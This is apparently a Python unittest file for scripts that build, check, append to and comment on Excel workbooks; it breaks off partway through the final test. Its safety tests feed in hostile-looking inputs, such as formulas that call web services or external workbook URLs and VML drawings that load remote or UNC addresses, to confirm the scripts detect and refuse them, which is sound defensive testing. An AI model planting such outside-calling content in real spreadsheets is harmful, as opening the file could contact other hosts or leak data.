"""Needs: pip install openpyxl. Run: python -m unittest discover -s tests"""
import datetime
import importlib.util
import json
import os
import re
import subprocess
import sys
import tempfile
import time
import unittest
import zipfile
from pathlib import Path

import openpyxl
from openpyxl.chart import BarChart, Reference
from openpyxl.formatting.rule import CellIsRule
from openpyxl.styles import PatternFill
from openpyxl.worksheet.datavalidation import DataValidation

SCRIPTS = Path(__file__).resolve().parents[1] / "skills" / "xlsx" / "scripts"
# each skill has its own helpers.py: load by path under a unique name so the three test modules do not clash
_spec = importlib.util.spec_from_file_location("zero1_xlsx_helpers", SCRIPTS / "helpers.py")
h = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(h)
sys.path.insert(0, str(SCRIPTS))  # excel.py and describe.py import their neighbours
_spec = importlib.util.spec_from_file_location("zero1_xlsx_excel", SCRIPTS / "excel.py")
excel = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(excel)
excel.refs = sys.modules["refs"]

_spec = importlib.util.spec_from_file_location("zero1_xlsx_describe", SCRIPTS / "describe.py")
describe_module = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(describe_module)
import render  # noqa: E402
sys.path.remove(str(SCRIPTS))


def run(script, *args):
    return subprocess.run([sys.executable, str(SCRIPTS / script), *map(str, args)], capture_output=True, text=True)


class XlsxScripts(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())

    def test_helpers_build_a_workbook_that_passes_the_check(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "Dati"
        h.write_rows(ws, [["Voce", "Quantità", "Prezzo", "Totale"], ["A", 2, 10.5, "=B2*C2"], ["B", 3, 7, "=B3*C3"],
                          ["Totale", "=SUM(B2:B3)", "", "=SUM(D2:D3)"]])
        h.style_header(ws)
        for r in range(2, 5):
            ws.cell(row=r, column=3).number_format = h.EUR
            ws.cell(row=r, column=4).number_format = h.EUR
        h.mark_input(ws["B2"], ws["B3"], ws["C2"], ws["C3"])
        h.autofit_columns(ws)
        h.fit_to_page(ws)
        dv = DataValidation(type="list", formula1='"A,B"', allow_blank=True)
        ws.add_data_validation(dv)
        dv.add("A2:A3")
        ws.conditional_formatting.add("D2:D3", CellIsRule(operator="greaterThan", formula=["20"], fill=PatternFill("solid", bgColor="FFC7CE")))
        chart = BarChart()
        chart.add_data(Reference(ws, min_col=4, min_row=1, max_row=3), titles_from_data=True)
        chart.title, chart.x_axis.delete, chart.y_axis.delete = "Totali", False, False
        ws.add_chart(chart, "F2")
        summary = wb.create_sheet("Riepilogo")
        summary["A1"] = "Totale"
        summary["B1"] = "=Dati!D4"
        from openpyxl.workbook.defined_name import DefinedName
        summary["A2"] = "Aliquota"
        summary["B2"] = 0.22
        wb.defined_names["Aliquota"] = DefinedName("Aliquota", attr_text="Riepilogo!$B$2")
        wb.calculation.fullCalcOnLoad = True
        path = self.tmp / "ok.xlsx"
        wb.save(path)
        r = run("describe.py", path, "--check")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("defined names: Aliquota", r.stdout)
        self.assertIn("freeze=A2", r.stdout)
        self.assertIn("charts=1", r.stdout)
        self.assertIn("no cached results yet", r.stdout)
        self.assertIn("openpyxl rewrites them", r.stdout)  # charts are not dropped, only rewritten
        self.assertNotIn("would drop them", r.stdout)

    def test_check_flags_errors_missing_sheets_and_text_numbers(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        ws["A1"] = "Valore"
        ws["A2"] = "1.234,50"          # number stored as text
        ws["B2"] = "=Mancante!A1"      # sheet does not exist
        ws["B3"] = "=#REF!+1"
        ws["B4"] = '="Fatto!"'          # a '!' inside a string is not a sheet reference
        ws["C1"] = "#DIV/0!"           # error value stored in the cell
        path = self.tmp / "bad.xlsx"
        wb.save(path)
        r = run("describe.py", path, "--check")
        self.assertEqual(r.returncode, 1)
        for needle in ("text that looks like a number", "does not exist: 'Mancante'", "contains #REF!", "#DIV/0!"):
            self.assertIn(needle, r.stdout)
        self.assertNotIn("Fatto", r.stdout.split("== check")[1])

    def test_recalc_without_libreoffice_says_so(self):
        r = run("recalc.py", self.tmp / "x.xlsx")
        if r.returncode == 0:
            self.skipTest("LibreOffice present")
        self.assertIn("LibreOffice", r.stdout + r.stderr)

    def test_recalc_inplace_refuses_to_drop_macros(self):
        path = self.tmp / "m.xlsm"
        openpyxl.Workbook().save(path)
        before = path.read_bytes()
        r = run("recalc.py", path, "--inplace")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("macro", r.stderr)
        self.assertEqual(path.read_bytes(), before)

    def test_codes_with_leading_zeros_are_not_numbers_as_text(self):
        wb = openpyxl.Workbook()
        for row in (["Codice"], ["00184"], ["01234567890"], ["0,5"], ["12"]):
            wb.active.append(row)
        path = self.tmp / "cap.xlsx"
        wb.save(path)
        out = run("describe.py", path, "--check").stdout.split("== check")[1]
        self.assertNotIn("00184", out)
        self.assertNotIn("01234567890", out)
        self.assertIn("'0,5'", out)
        self.assertIn("'12'", out)

    def test_existing_pivot_tables_survive_and_are_not_reported_as_lost(self):
        from openpyxl.pivot.cache import CacheDefinition, CacheField, CacheSource, SharedItems, WorksheetSource
        from openpyxl.pivot.table import Location, TableDefinition
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.append(["a", "b"])
        ws.append(["x", 1])
        pivot = TableDefinition(name="P", cacheId=1, dataCaption="Valori",
                                location=Location(ref="D1:E3", firstHeaderRow=1, firstDataRow=1, firstDataCol=1))
        pivot.cache = CacheDefinition(
            cacheSource=CacheSource(type="worksheet", worksheetSource=WorksheetSource(ref="A1:B2", sheet="Sheet")),
            cacheFields=[CacheField(name=n, sharedItems=SharedItems()) for n in "ab"])
        ws.add_pivot(pivot)
        first, second = self.tmp / "p1.xlsx", self.tmp / "p2.xlsx"
        wb.save(first)
        openpyxl.load_workbook(first).save(second)
        self.assertEqual([p.name for p in openpyxl.load_workbook(second).active._pivots], ["P"])
        self.assertNotIn("pivot", run("describe.py", second).stdout)

    def test_add_table_writes_numeric_headers_as_text(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        h.write_rows(ws, [["Voce", 2025, 2026], ["A", 1, 2]])
        h.add_table(ws)
        path = self.tmp / "t.xlsx"
        wb.save(path)
        again = openpyxl.load_workbook(path).active
        self.assertEqual([again["B1"].value, again["C1"].value], ["2025", "2026"])
        self.assertEqual(again.tables["Dati"].column_names, ["Voce", "2025", "2026"])
        self.assertEqual(again["B2"].value, 1)

    def presentation(self, **theme_args):
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "Riepilogo"
        t = h.theme("verde", **theme_args)
        row = h.title_block(ws, "Vendite 2027", "Euro, gennaio-marzo 2027", t)
        row = h.kpi_row(ws, row, [("Totale", "=B11", h.EUR0)], t)
        h.data_table(ws, [["Mese", "Vendite", "Resi"], ["Gen", 1200, -10], ["Feb", 1350, -20], ["Mar", 900, -5],
                          ["Totale", "=SUM(B8:B10)", "=SUM(C8:C10)"]], row, t, formats={"B": h.EUR0, "C": h.EUR0},
                     total_rows=[11])
        h.autofit_columns(ws)
        for kind, data in (("column", "B7:C10"), ("bar", "C7:C10"), ("line", "B7:C10"), ("doughnut", "B7:B10")):
            h.add_chart(ws, kind, data, "A8:A10", f"Grafico {kind}", theme_=t)
        h.fit_to_page(ws)
        path = self.tmp / "p.xlsx"
        h.save(wb, path)
        return ws, path

    def test_charts_have_title_axes_colours_and_alt_text(self):
        ws, path = self.presentation()
        r = run("describe.py", path, "--check")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        with zipfile.ZipFile(path) as z:
            drawing = z.read("xl/drawings/drawing1.xml").decode()
            charts = [z.read(f"xl/charts/chart{n}.xml").decode() for n in (1, 2, 3, 4)]
        self.assertEqual(drawing.count('descr="Grafico:'), 4)
        self.assertNotIn("legend>", charts[1])  # one series: no legend
        self.assertIn("2D5F3F", charts[0])
        anchors = [c.anchor for c in ws._charts]
        self.assertEqual(len(set(anchors)), 4)  # stacked below each other, not on top
        self.assertFalse(ws.sheet_view.showGridLines)
        self.assertEqual(ws.row_breaks.brk != [], True)  # four charts do not fit one page
        self.assertIsNone(openpyxl.load_workbook(path).active.print_title_cols)

    def test_column_axis_of_typed_positive_values_starts_at_zero(self):
        wb = openpyxl.Workbook()
        h.write_rows(wb.active, [["Mese", "V"], ["Gen", 1200], ["Feb", 1350]])
        self.assertEqual(h.add_chart(wb.active, "column", "B1:B3", "A2:A3", "T").y_axis.scaling.min, 0)
        wb.active["B2"] = -5  # a known negative leaves the axis to Excel
        self.assertIsNone(h.add_chart(wb.active, "column", "B1:B3", "A2:A3", "T").y_axis.scaling.min)

    def test_six_chart_colours_stay_apart_in_every_theme_and_brand(self):
        for name in h.THEMES:
            for brand in (None, "#F2A900", "#C2701C", "#000000", "#777777", "#E30613"):
                colors = h.series_colors(h.theme(name, brand))
                closest = min(h._distance(a, b) for i, a in enumerate(colors) for b in colors[:i])
                self.assertGreater(closest, 60, (name, brand, colors))
        wb = openpyxl.Workbook()
        h.write_rows(wb.active, [["Area", "V"]] + [[f"a{i}", i + 1] for i in range(7)])
        chart = h.add_chart(wb.active, "doughnut", "B1:B6", "A2:A6", "T", theme_="verde", brand="#F2A900")
        fills = [p.spPr.solidFill.srgbClr for p in chart.series[0].dPt]
        self.assertEqual(len(set(fills)), 5)
        with self.assertRaises(ValueError):
            h.add_chart(wb.active, "doughnut", "B1:B8", "A2:A8", "T")

    def test_formula_columns_start_at_zero_and_check_reports_hidden_negatives(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        h.write_rows(ws, [["Mese", "V"], ["Gen", "=1200"], ["Feb", "=-50"]])
        self.assertEqual(h.add_chart(ws, "column", "B1:B3", "A2:A3", "T").y_axis.scaling.min, 0)
        ws["B2"], ws["B3"] = 1200, -50  # what a recalculated copy holds in its cache
        path = self.tmp / "neg.xlsx"
        h.save(wb, path)
        r = run("describe.py", path, "--check")
        self.assertIn("hides values below its axis minimum 0", r.stdout)

    def test_table_gap_and_equal_key_figure_cards(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        h.title_block(ws, "Titolo")
        row = h.kpi_row(ws, 3, [("A", "=B8", h.EUR0), ("B", "=C8", h.EUR0), ("C", "=B8", h.EUR0)])
        h.data_table(ws, [["Descrizione molto lunga della voce di spesa", "Scadenza", "Stato"],
                          ["Manutenzione del verde pubblico comunale", datetime.date(2026, 9, 1), "Aperta"]], row,
                     formats={"B": h.DATE})
        h.autofit_columns(ws)
        self.assertEqual((ws.cell(row, 3).alignment.indent, ws.cell(row + 1, 3).alignment.indent), (1, 1))
        merged = {m.min_col: m for m in ws.merged_cells.ranges if m.min_row == 3}
        cards, col = [], 1
        for _ in range(3):
            last = merged[col].max_col if col in merged else col
            cards.append(sum(h.col_width(ws, c) * 7 + 5 for c in range(col, last + 1)))
            col = last + 1
        self.assertLess(max(cards) - min(cards), 2, cards)

    def test_brand_colour_too_light_is_darkened_and_reported(self):
        t = h.theme(brand="#F2A900")
        self.assertNotEqual(t["primary"], "F2A900")
        self.assertIn("F2A900", t["note"])
        self.assertNotIn("note", h.theme(brand="#1F3A5F"))
        with self.assertRaises(ValueError):
            h.theme(brand="red")

    def test_check_flags_hidden_axes_untitled_chart_narrow_column_and_tiny_print(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.append(["Voce", "Importo con descrizione lunga", "x"])
        ws.append(["A", 123456789, 1])
        ws["B2"].number_format = h.EUR
        ws.column_dimensions["B"].width = 6
        for i in range(4, 40):
            ws.cell(1, i, "colonna")
            ws.column_dimensions[openpyxl.utils.get_column_letter(i)].width = 20
        ws.sheet_properties.pageSetUpPr.fitToPage = True
        chart = BarChart()
        chart.add_data(Reference(ws, min_col=2, min_row=1, max_row=2), titles_from_data=True)
        ws.add_chart(chart, "A5")
        path = self.tmp / "ugly.xlsx"
        wb.save(path)
        r = run("describe.py", path, "--check")
        self.assertEqual(r.returncode, 1, r.stdout)
        for needle in ("has no title", "hidden axis", "shows ####", "unreadable", "text is cut off"):
            self.assertIn(needle, r.stdout)

    def test_fit_to_page_splits_a_very_wide_sheet_instead_of_shrinking_it(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.append(["x"] * 40)
        for i in range(1, 41):
            ws.column_dimensions[openpyxl.utils.get_column_letter(i)].width = 20
        h.fit_to_page(ws)
        self.assertEqual((ws.page_setup.scale, ws.print_title_cols), (60, "$A:$A"))
        self.assertEqual(ws.page_setup.orientation, "landscape")

    def test_excel_script_validates_arguments_and_never_overwrites(self):
        path = self.tmp / "a.xlsx"
        openpyxl.Workbook().save(path)
        before = path.read_bytes()
        base = ("append-row", path, "--sheet", "Sheet", "--row", "3", "--kind", "continue")
        for extra, needle in ((("--out", path), "already exists"),
                              (("--out", self.tmp / "b.xlsx", "--values", "[1]"), "JSON object"),
                              (("--out", self.tmp / "b.xlsm"), "must end in .xlsx")):
            r = run("excel.py", *base, *extra)
            self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
            self.assertIn(needle, r.stderr)
        self.assertEqual(path.read_bytes(), before)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_append_row_extends_totals_chart_and_print_area(self):
        _, path = self.presentation()
        out = self.tmp / "q.xlsx"
        r = run("excel.py", "append-row", path, "--sheet", "Riepilogo", "--row", "10",
                "--values", '{"A": "Apr", "B": 1000, "C": -1}', "--kind", "continue", "--out", out)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        ws = openpyxl.load_workbook(out)["Riepilogo"]
        self.assertEqual([ws["A10"].value, ws["A11"].value, ws["B11"].value], ["Mar", "Apr", 1000])
        self.assertEqual(ws["B12"].value, "=SUM(B8:B11)")
        self.assertTrue(ws._charts[0].series[0].val.numRef.f.endswith("$B$8:$B$11"))

    # ---- append: nothing is guessed ----
    def test_append_needs_the_kind_and_checks_the_choices(self):
        wb = openpyxl.Workbook()
        h.write_rows(wb.active, [["Mese", "Ricavi"], ["Gen", 10]])
        path = self.tmp / "v.xlsx"
        h.save(wb, path)
        base = ("excel.py", "append-row", path, "--sheet", "Sheet", "--row", "2", "--values", '{"A": "Feb"}',
                "--out", self.tmp / "w.xlsx")
        self.assertIn("--kind continue", run(*base).stderr)
        self.assertIn("--format", run(*base, "--kind", "separate").stderr)
        self.assertIn("ID=formula", run(*base, "--kind", "continue", "--set", "Sheet!B3").stderr)
        threaded = self.rewrite(path, "t.xlsx", {"xl/threadedComments/threadedComment1.xml": b"<t/>"})
        refused = run("excel.py", "append-row", threaded, *base[3:], "--kind", "continue")
        self.assertIn("threaded comments", refused.stderr)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_timeout_during_startup_leaves_no_excel_behind(self):
        def running():
            out = subprocess.run(["tasklist", "/fi", "imagename eq EXCEL.EXE", "/fo", "csv", "/nh"],
                                 capture_output=True, text=True).stdout
            return {line.split(",")[1].strip('"') for line in out.splitlines() if line.startswith('"')}

        path = self.tmp / "s.xlsx"
        openpyxl.Workbook().save(path)
        before = running()
        code, output = excel.run("check", path, timeout=1)
        time.sleep(3)
        self.assertEqual((code, running() - before), (2, set()), output)

    # ---- continue: a closed list of forms ----
    def state(self, line=None, formulas=None, **more):
        """A workbook as excel.py hands it to plan(): block A1:G4 of sheet S, headers in row 1."""
        cells = {(1, c): (None, f"H{c}") for c in range(1, 8)}
        cells.update({(r, c): (None, float(r * c)) for r in range(2, 5) for c in range(1, 8)})
        for where, formulas_ in (("line", {f"{'ABCDEFG'[int(k) - 1]}4": f for k, f in (line or {}).items()}),
                                 ("cells", formulas or {})):
            for address, formula in formulas_.items():
                column, row = excel.refs._cells(address)[:2]
                cells[row, column] = (formula, 1.0)
        return dict({"sheet": "S", "cf": [], "validations": {}, "tables": {}, "names": {}, "series": {}, "print": {},
                     "pivots": [], "sparklines": {}, "shown": [], "cells": {"S": cells}}, **more)

    def after(self, before, formulas, line=None, blank=None):
        """The workbook after the new line under row 4: what below it moved one row down."""
        move = lambda key: (key[0] + 1, key[1]) if key[0] > 4 else key
        cells = {s: {(move(k) if s == "S" else k): v for k, v in c.items()} for s, c in before["cells"].items()}
        blank = {s: dict(c) for s, c in cells.items()}
        for address, formula in formulas.items():
            column, row = excel.refs._cells(address)[:2]
            cells["S"][row, column] = (formula, 1.0)
        cells["S"].update({(5, c): v for c, v in (line or {}).items()})
        return dict(before, cells=cells, blank=blank)

    def plan(self, state, choices=None, given=()):
        return excel.plan(state, True, 4, "continue", set(given), choices)

    def pending(self, state, **kw):
        return {p["id"] for p in self.plan(state, **kw)["pending"]}

    def test_rule1_every_reader_of_the_old_last_line_is_found(self):
        state = self.state(formulas={"I9": "=B2+B3+B4", "I10": "=$B$4", "I11": "=SUM(B1:B3)"},
                           names={"Ultimo": "=S!$B$4"}, series={"S|1|1": "=SERIES(,S!$A$4,S!$B$4,1)"},
                           cf=[["S", "B2:B4", "=$B$4>0"]], validations={"S": ["=$B$2:$B$4"]})
        state["cells"]["T"] = {(1, 1): ("=SUM(S!B4:C4)", 1.0)}
        self.assertEqual(self.pending(state), {"S!I9", "S!I10", "T!A1", "nome:Ultimo", "grafico:1/serie:1",
                                               "cf:S!B2:B4", "dv:S#1"})

    def test_rule2_only_the_whole_block_in_a_known_function_is_safe(self):
        for formula in ("=SUM(B2:B4)", "=AVERAGE($B$2:$B$4)", "=SUBTOTAL(109,B2:B4)", "=SUM(B1:B4)"):
            self.assertEqual(self.pending(self.state(formulas={"B5": formula})), set(), formula)
        for formula in ("=SUM(B3:B4)", "=MEDIAN(B2:B4)", "=SUM(B$2:B4)"):
            self.assertEqual(self.pending(self.state(formulas={"B5": formula})), {"S!B5"}, formula)
        for header in (None, 2026.0):  # where the block begins is not certain: nothing is safe
            state = self.state(formulas={"B5": "=SUM(B2:B4)"})
            state["cells"]["S"][1, 2] = (None, header)
            self.assertEqual(self.pending(state), {"S!B5"}, header)
        self.assertEqual(self.pending(self.state({"5": "=B4*C4"})), set())
        self.assertEqual(self.pending(self.state({"5": "=B3*2"})), {"nuova:S!E5"})

    def test_rule3_the_choices_say_what_each_option_writes(self):
        item = self.plan(self.state(formulas={"I9": "=SUM(B4:B4)"}))["pending"][0]
        self.assertEqual((item["extend"], item["keep"]), ("=SUM(B4:B5)", "=SUM(B4:B4)"))
        item = self.plan(self.state(formulas={"I9": "=B2+B3+B4"}))["pending"][0]
        self.assertIsNone(item["extend"])  # moving one cell would drop a line

    def test_rule4_every_listed_reader_needs_one_choice(self):
        state = self.state(formulas={"I9": "=SUM(B4:B4)", "I10": "=B4"})
        for bad in ({"extend": ["S!Z1"]}, {"extend": ["S!I9"], "keep": ["s!i9"]}):
            with self.assertRaises(excel.Refused, msg=bad):
                self.plan(state, bad)
        planned = self.plan(state, {"extend": ["S!I9"]})
        self.assertEqual([p["id"] for p in planned["pending"]], ["S!I10"])
        planned = self.plan(state, {"extend": ["s!i9"], "set": {"S!I10": "=B5"}})
        self.assertEqual(planned["pending"], [])
        self.assertEqual([planned["expected"]["formulas"][k] for k in ("S!I10", "S!I11")], ["=SUM(B4:B5)", "=B5"])
        given = self.state(formulas={"B5": "=SUM(B3:B4)"})
        self.assertEqual(self.pending(given, given={2}), {"S!B5"})  # a value given does not excuse the readers

    def test_rule6_nothing_changes_without_a_reader_that_was_extended(self):
        before = self.state(formulas={"B5": "=SUM(B2:B4)", "C2": "=B2/$B$5"}, names={"Primo": "=S!$B$4"})
        before["cells"]["T"] = {(1, 1): ("=S!B4", 30.0)}
        planned = self.plan(before, {"keep": ["T!A1", "nome:Primo"]})
        good = self.after(before, {"B6": "=SUM(B2:B5)", "C2": "=B2/$B$6"})
        self.assertEqual(excel.compare(before, good, planned, True, 4, "continue")[1], [])
        moved = dict(good, names={"Primo": "=S!$B$5"}, cells=dict(good["cells"], T={(1, 1): ("=S!B5", 30.0)}))
        self.assertEqual(len(excel.compare(before, moved, planned, True, 4, "continue")[1]), 2)
        stray = dict(good, cells=dict(good["cells"], S=dict(good["cells"]["S"], **{})))
        stray["cells"]["S"][2, 7] = (None, 99.0)
        self.assertIn("would change", excel.compare(before, stray, planned, True, 4, "continue")[1][0])

    def test_the_new_line_must_hold_what_was_asked(self):
        before = self.state(formulas={"C4": "=B4*2"})
        planned = excel.plan(before, True, 4, "continue", {1, 2})
        after = self.after(before, {}, line={1: (None, "Apr"), 2: (None, 7.0), 3: ("=B5*2", 14.0)})
        asked = {1: "Apr", 2: 7}
        wrong = dict(after, cells={"S": dict(after["cells"]["S"])})
        wrong["cells"]["S"][5, 3] = ("=B4*2", excel.refs.Error("#N/A"))
        found = excel.compare(before, wrong, planned, True, 4, "continue", asked)[1]
        self.assertTrue(any("position 3" in p for p in found) and any("error" in p for p in found), found)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_rule3_and_7_a_doubt_saves_nothing_and_the_original_is_not_touched(self):
        rows = [["Mese", "Importo", "Ultimi 2"], ["Gen", 10, None], ["Feb", 20, None], ["Mar", 30, "=SUM(B3:B4)"]]
        r, out = self.append(rows, {"A": "Apr", "B": 40})
        self.assertEqual((r.returncode, out.exists()), (3, False), r.stdout + r.stderr)
        for text in ("ID: Dati!C4", "--extend: =SUM(B3:B5)   -> 90", "--keep: =SUM(B3:B4)   -> 50"):
            self.assertIn(text, r.stdout)
        original = (self.tmp / "in.xlsx").read_bytes()
        r = run("excel.py", "append-row", self.tmp / "in.xlsx", "--sheet", "Dati", "--row", "4", "--kind", "continue",
                "--values-file", self.tmp / "v.json", "--out", out, "--set", "Dati!C4==SUM(B4:B5)", "--keep", "nuova:Dati!C5")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(openpyxl.load_workbook(out)["Dati"]["C4"].value, "=SUM(B4:B5)")
        self.assertIn("50 -> 70", r.stdout)
        self.assertEqual((self.tmp / "in.xlsx").read_bytes(), original)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_a_name_on_one_cell_of_the_last_line_is_listed_even_if_nobody_uses_it(self):
        rows = [["Voce", "Imp"], ["a", 10], ["b", 20]]

        def local(wb):
            wb["Dati"].defined_names["Qui"] = openpyxl.workbook.defined_name.DefinedName("Qui", attr_text="Dati!$B$3")

        r, out = self.append(rows, {"A": "c", "B": 40}, names=[("Ultimo", "Dati!$B$3")], prepare=local)
        self.assertEqual((r.returncode, out.exists()), (3, False), r.stdout + r.stderr)
        self.assertIn("ID: nome:Ultimo", r.stdout)
        self.assertIn("ID: nome:Dati!Qui", r.stdout)
        r, out = self.append(rows, {"A": "c", "B": 40}, names=[("Ultimo", "Dati!$B$3")], prepare=local,
                             extra=("--extend", "nome:Ultimo", "--keep", "nome:Dati!Qui"))
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        wb = openpyxl.load_workbook(out)
        self.assertEqual([wb.defined_names["Ultimo"].attr_text, wb["Dati"].defined_names["Qui"].attr_text],
                         ["Dati!$B$4", "Dati!$B$3"])

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_rule5_a_separate_line_that_changes_an_old_result_is_not_saved(self):
        rows = [["Voce", "Imp"], ["a", 10], ["b", 20], [None, None], ["Totale", "=SUM(B2:B4)"]]
        r, out = self.append(rows, {"A": "x", "B": 5}, kind="separate", row=3)
        self.assertEqual((r.returncode, out.exists()), (1, False), r.stdout + r.stderr)
        r, out = self.append(rows, {"A": "x", "B": 5}, row=4)  # an empty line is not the last one
        self.assertEqual((r.returncode, out.exists()), (2, False), r.stdout + r.stderr)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_never_saves_a_new_line_that_shows_an_error(self):
        wb = openpyxl.Workbook()
        h.write_rows(wb.active, [["Art", "Prezzo"], ["a", "=VLOOKUP(A2,Listino!$A$1:$B$2,2,FALSE)"]])
        h.write_rows(wb.create_sheet("Listino"), [["a", 1], ["b", 2]])
        path, out = self.tmp / "v.xlsx", self.tmp / "v2.xlsx"
        wb.save(path)
        base = ("excel.py", "append-row", path, "--sheet", "Sheet", "--row", "2", "--kind", "continue", "--out", out)
        r = run(*base, "--values", '{"A": "zzz"}')
        self.assertEqual((r.returncode, out.exists()), (1, False), r.stdout + r.stderr)
        r = run(*base, "--values", '{"A": "b"}')
        self.assertEqual((r.returncode, out.exists()), (0, True), r.stdout + r.stderr)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_writes_array_style_formulas_as_modern_excel_does(self):
        wb = openpyxl.Workbook()
        h.write_rows(wb.active, [["Voce", "Importo", "Nota"], ["a", 1], ["b", 2]])
        path, out = self.tmp / "f.xlsx", self.tmp / "f2.xlsx"
        wb.save(path)
        r = run("excel.py", "append-row", path, "--sheet", "Sheet", "--row", "3", "--kind", "continue", "--values",
                '{"A": "c", "B": 3, "C": "=SUM((B2:B3>1)*B2:B3)"}', "--out", out)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)  # implicit intersection would give #VALUE!

    # ---- safety ----
    def test_only_known_local_functions_are_opened(self):
        for formula in ('=_xlfn.MAP("x",_xleta.WEBSERVICE)', "=_xlfn.STOCKHISTORY(A1,1)", "=_xlfn.TRANSLATE(A1)",
                        "=FOO(1)", '=(_xlfn.WEBSERVICE)("x")', "='a\"b'!A1&'http://h/[x.xlsx]S'!A1",
                        "=[http://h/x.xlsx]S!A1", "='http://h/x.xlsx'!Nome", "=_xlfn.COPILOT(A1)"):
            self.assertIsNotNone(excel.outside_call(formula), formula)
        for formula in ('=_xlfn.XLOOKUP(A1,B:B,C:C)', '=_xlfn.MAP(A1:A3,_xleta.ABS)', '="WEBSERVICE(x)|"&SUM(A1)',
                        "=_xlfn.LET(_xlpm.f,_xlfn.LAMBDA(_xlpm.x,_xlpm.x),_xlpm.f(A1))", "=Doppio(A1)+Tab[FOO (x)]"):
            self.assertIsNone(excel.outside_call(formula, {"Doppio"}), formula)

    def test_drawings_that_load_an_address_and_publish_items_are_refused(self):
        wb = openpyxl.Workbook()
        wb.active["A1"].comment = openpyxl.comments.Comment("n", "a")
        path = self.tmp / "v.xlsx"
        wb.save(path)
        with zipfile.ZipFile(path) as z:
            vml = next(n for n in z.namelist() if n.endswith(".vml"))
        head = '<xml xmlns:v="urn:schemas-microsoft-com:vml">'
        for body in ('<v:fill src="http://127.0.0.1:9/a.png"/></xml>', '<v:imagedata src="\\\\h\\a.png"/></xml>',
                     '<v:fill src="&#104;ttp://127.0.0.1:9/a"/></xml>', "<v:shape></xml>"):
            bad = self.rewrite(path, "bad.xlsx", {vml: (head + body).encode()})
            with self.assertRaises(excel.Refused, msg=body), tempfile.TemporaryDirectory() as folder:
                excel.safe_copy(bad, folder)
        published = self.linked(path, "pub.xlsx", "xl/x.xml", b"<a><webPublishItem/></a>", "worksheet",
                                "application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml")
        with self.assertRaises(excel.Refused), tempfile.TemporaryDirectory() as folder:
            excel.safe_copy(published, folder)

    def test_comment_writes_only_the_comment_parts(self):
        wb = openpyxl.Workbook()
        wb.active["A1"] = 2
        wb.active["B1"] = "=A1*270"
        first = self.tmp / "f.xlsx"
        wb.save(first)
        with zipfile.ZipFile(first) as z:
            sheet, book = z.read("xl/worksheets/sheet1.xml"), z.read("xl/workbook.xml")
        # what openpyxl would silently drop: saved values with manual calculation, a quoted list, a background picture
        sheet = sheet.replace(b"<v></v>", b"<v>540</v>").replace(b"<v />", b"<v>540</v>").replace(b"<v/>", b"<v>540</v>")
        sheet = sheet.replace(b"</worksheet>", b'<picture xmlns:r="http://schemas.openxmlformats.org/officeDocument/'
                                               b'2006/relationships" r:id="rId9"/><extLst><ext uri="{x}"/></extLst></worksheet>')
        book = re.sub(rb"<calcPr[^>]*/>", b'<calcPr calcMode="manual"/>', book)
        path = self.rewrite(first, "l.xlsx", {"xl/worksheets/sheet1.xml": sheet, "xl/workbook.xml": book,
                                              "customXml/item1.xml": "<DataMashup/>".encode("utf-16")})
        out = self.tmp / "o.xlsx"
        r = run("comment.py", path, "--sheet", "Sheet", "--cell", "B1", "--text", "x < y & _x0041_", "--out", out)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        with zipfile.ZipFile(path) as old, zipfile.ZipFile(out) as new:
            for name in old.namelist():
                if name not in ("[Content_Types].xml", "xl/worksheets/sheet1.xml"):
                    self.assertEqual(old.read(name), new.read(name), name)
            after = new.read("xl/worksheets/sheet1.xml")
            self.assertLess(after.index(b"legacyDrawing"), after.index(b"<picture"))
            self.assertEqual(re.sub(rb"<legacyDrawing[^>]*/>", b"", after), sheet)

    def test_comment_leaves_a_header_picture_drawing_alone(self):
        wb = openpyxl.Workbook()
        wb.active["A1"] = 1
        first = self.tmp / "h.xlsx"
        wb.save(first)
        r = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
        with zipfile.ZipFile(first) as z:
            sheet = z.read("xl/worksheets/sheet1.xml")
        sheet = sheet.replace(b"</worksheet>", f'<legacyDrawingHF xmlns:r="{r}" r:id="rId7"/></worksheet>'.encode())
        path = self.rewrite(first, "h2.xlsx", {
            "xl/worksheets/sheet1.xml": sheet, "xl/drawings/vmlDrawing9.vml": b"<xml></xml>",
            "xl/worksheets/_rels/sheet1.xml.rels": f'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId7" Type="{r}/vmlDrawing" Target="../drawings/vmlDrawing9.vml"/></Relationships>'.encode()})
        out = self.tmp / "o.xlsx"
        done = run("comment.py", path, "--sheet", "Sheet", "--cell", "A1", "--text", "x", "--out", out)
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        with zipfile.ZipFile(out) as z:
            self.assertEqual(z.read("xl/drawings/vmlDrawing9.vml"), b"<xml></xml>")
            xml = z.read("xl/worksheets/sheet1.xml")
